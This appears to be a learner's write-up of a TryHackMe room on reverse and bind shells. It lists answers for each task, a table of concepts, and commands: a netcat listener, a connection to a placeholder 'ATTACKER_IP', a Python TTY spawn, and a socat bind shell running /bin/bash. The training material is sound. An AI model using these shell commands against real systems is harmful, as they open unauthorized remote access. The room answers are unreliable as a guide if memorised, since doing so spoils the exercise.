# Shells & Listeners Fundamentals

> TryHackMe Room — Cybersecurity Learning Path

## Overview

This room introduces the fundamentals of remote shells and listeners in penetration testing. It covers reverse shells, bind shells, common networking tools, shell stabilization, encrypted connections, and practical exercises on Linux and Windows.

## Learning Objectives

- Understand the difference between reverse and bind shells.
- Use Netcat and Socat to establish remote shells.
- Stabilize basic shells into interactive TTY sessions.
- Understand shell behavior and terminal limitations.
- Explore encrypted shell connections.
- Practise remote shell techniques in Linux and Windows environments.

## Tasks and Answers

### Task 1 — Introduction

No answer needed.

### Task 2 — Reverse vs Bind Shells

1. `R`
2. `T`
3. `R`

### Task 3 — Tools for Remote Shells

1. `socat`
2. `msfvenom`

### Task 4 — Working with Netcat

1. `-l`
2. `nc 10.10.10.11 8090`
3. `-n`

### Task 5 — Working with Socat

1. `TCP-L:8080`
2. `pipes`

### Task 6 — Shell Stabilisation

1. `fg`
2. `stty cols 238`
3. `sudo python3 -m http.server 80`

### Task 7 — Encrypted Shells

1. `verify=0`
2. `-newkey rsa:2048`

### Task 8 — Windows Practice Box

No answer needed.

### Task 9 — Conclusion

No answer needed.

## Key Concepts and Tools

| Concept / Tool | Description |
|---|---|
| Reverse Shell | The target initiates a connection back to the attacker's machine. |
| Bind Shell | The target opens a listening port and waits for an incoming connection. |
| Listener | A service waiting for an incoming network connection. |
| Netcat (nc) | A networking utility used to establish TCP/UDP connections and listeners. |
| Socat | A versatile tool for bidirectional data transfer between endpoints. |
| TTY | A terminal interface that provides interactive shell features. |
| Shell Stabilisation | Improving a basic shell to support interactive terminal behavior. |
| rlwrap | A utility that adds readline functionality to command-line programs. |
| msfvenom | Metasploit tool used to generate payloads. |
| TLS | Protocol used to encrypt communication over a network. |

## Important Commands

### Netcat Listener

```bash
nc -lvnp 4444
```

### Netcat Connection

```bash
nc ATTACKER_IP 4444
```

### Python TTY Stabilisation

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

### Socat Listener

```bash
socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/bash
```

## Disclaimer

This write-up is intended for educational purposes and documents exercises completed in the TryHackMe training environment.

Remote shell techniques should only be used on systems you own or have explicit authorization to test.

## Room Link

[TryHackMe — Shells & Listeners Fundamentals](https://tryhackme.com/)
